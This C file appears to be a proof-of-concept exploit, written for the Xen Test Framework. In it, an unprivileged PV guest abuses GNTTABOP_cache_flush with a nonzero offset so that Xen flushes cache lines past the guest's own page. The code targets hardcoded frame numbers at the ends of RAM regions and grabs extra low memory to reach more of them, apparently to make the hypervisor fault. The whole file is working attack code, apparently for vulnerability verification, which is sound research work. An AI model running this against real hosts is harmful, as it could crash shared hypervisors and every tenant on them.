/*
 * EXP-U67-ver PoC: an unprivileged x86 PV guest cleans one byte of its own
 * page with GNTTABOP_cache_flush.  On x86 Xen 4.19 and 4.20 the flush covers
 * [page + offset, page + offset + 4096), so any offset above 0 also flushes
 * cache lines of the next page in Xen's own mapping.  Built twice: offset 4095
 * (this file) and offset 0 (the control in ../exp-u67-ver-cflush-ctl).
 */
#include <xtf.h>

#ifndef U67_OFFSET
#define U67_OFFSET 4095
#endif

#ifndef U67_LOW_BITS
#define U67_LOW_BITS 24
#endif

static const unsigned long region_end_mfns[] = {
    0x7ffUL, 0x80aUL, 0x80fUL, 0x7ed3eUL, 0x7f8ecUL, 0x7fedbUL, 0x7ffdeUL,
    0x13ffffUL,
};

#if defined(U67_BLIND)
const char test_title[] = "EXP-U67-ver GNTTABOP_cache_flush at offset 4095, no host knowledge";
#elif U67_OFFSET
const char test_title[] = "EXP-U67-ver GNTTABOP_cache_flush at offset 4095";
#else
const char test_title[] = "EXP-U67-ver GNTTABOP_cache_flush control at offset 0";
#endif

static unsigned long low_frames[256];

static long flush_own(unsigned long mfn, unsigned int offset,
                      unsigned int length)
{
    struct gnttab_cache_flush f = {
        .a.dev_bus_addr = (uint64_t)mfn << PAGE_SHIFT,
        .offset = offset,
        .length = length,
        .op = GNTTAB_CACHE_CLEAN,
    };

    return hypercall_grant_table_op(GNTTABOP_cache_flush, &f, 1);
}

static uint64_t tsc(void)
{
    uint32_t lo, hi;

    asm volatile ( "rdtsc" : "=a" (lo), "=d" (hi) );

    return ((uint64_t)hi << 32) | lo;
}

static void settle(void)
{
    uint64_t start = tsc();

    while ( tsc() - start < 6000000000ULL )
        hypercall_yield();
}

static bool owns(unsigned long nr, unsigned long mfn)
{
    unsigned long i;

    for ( i = 0; i < nr; ++i )
        if ( pfn_to_mfn(i) == mfn )
            return true;

    return false;
}

void test_main(void)
{
    unsigned long nr = pv_start_info->nr_pages, low = 0, i;
    unsigned int len = U67_OFFSET ? 1 : PAGE_SIZE;
    long rc;

    rc = flush_own(pfn_to_mfn(0), 0, PAGE_SIZE);
    printk("aligned whole-page flush of own mfn %#lx: rc=%ld\n",
           pfn_to_mfn(0), rc);
    if ( rc )
        return xtf_skip("Skip: GNTTABOP_cache_flush not available (rc=%ld)\n",
                        rc);

    for ( i = 0; i < nr; ++i )
        if ( pfn_to_mfn(i) < 0x100000UL )
            low++;

    for ( i = 0; !IS_DEFINED(U67_BLIND) && i < ARRAY_SIZE(region_end_mfns); ++i )
    {
        unsigned long mfn = region_end_mfns[i];

        if ( !owns(nr, mfn) )
        {
            printk("lab probe: mfn %#lx (last page of a RAM region) not owned, aligned flush rc=%ld\n",
                   mfn, flush_own(mfn, 0, PAGE_SIZE));
            continue;
        }

        printk("lab probe: own mfn %#lx (last page of a RAM region), flushing it at offset %u\n",
               mfn, U67_OFFSET);
        settle();
        rc = flush_own(mfn, U67_OFFSET, len);
        printk("lab probe: mfn %#lx flush returned rc=%ld\n", mfn, rc);
    }

    printk("flushing %lu own pages (%lu below 4 GiB), offset %u, length %u\n",
           nr, low, U67_OFFSET, len);
    settle();

    for ( i = 0; i < nr; ++i )
    {
        rc = flush_own(pfn_to_mfn(i), U67_OFFSET, len);
        if ( rc )
            return xtf_error("Error: pfn %#lx mfn %#lx rc=%ld\n",
                             i, pfn_to_mfn(i), rc);
    }

    {
        struct xen_memory_reservation res = {
            .extent_start = low_frames,
            .nr_extents = ARRAY_SIZE(low_frames),
            .mem_flags = U67_LOW_BITS,
            .domid = DOMID_SELF,
        };
        long got = hypercall_memory_op(XENMEM_increase_reservation, &res);
        unsigned long j;

        printk("pass 2: %ld new pages below 2^%u bytes\n", got, U67_LOW_BITS);
        for ( i = 0; !IS_DEFINED(U67_BLIND) && i < (got > 0 ? (unsigned long)got : 0); ++i )
            for ( j = 0; j < ARRAY_SIZE(region_end_mfns); ++j )
                if ( low_frames[i] == region_end_mfns[j] )
                {
                    printk("pass 2: got mfn %#lx (last page of a RAM region), flushing it at offset %u\n",
                           low_frames[i], U67_OFFSET);
                    settle();
                    rc = flush_own(low_frames[i], U67_OFFSET, len);
                    printk("pass 2: mfn %#lx flush returned rc=%ld\n",
                           low_frames[i], rc);
                }

        for ( i = 0; i < (got > 0 ? (unsigned long)got : 0); ++i )
            flush_own(low_frames[i], U67_OFFSET, len);

        nr += got > 0 ? got : 0;
    }

    xtf_success("Success: %lu own pages flushed, Xen still running\n", nr);
}
